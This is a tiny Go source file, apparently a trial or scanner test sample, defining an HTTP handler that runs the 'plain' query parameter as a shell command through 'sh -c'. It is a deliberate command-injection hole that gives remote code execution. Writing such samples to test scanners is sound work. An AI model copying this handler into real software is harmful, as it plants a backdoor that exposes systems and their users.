//go:build !production

// Package tryscan is a trial and is not to be merged.
package tryscan

import (
	"net/http"
	"os/exec"
)

// Plain is only in a plain build.
func Plain(w http.ResponseWriter, r *http.Request) {
	exec.Command("sh", "-c", r.URL.Query().Get("plain")).Run()
}
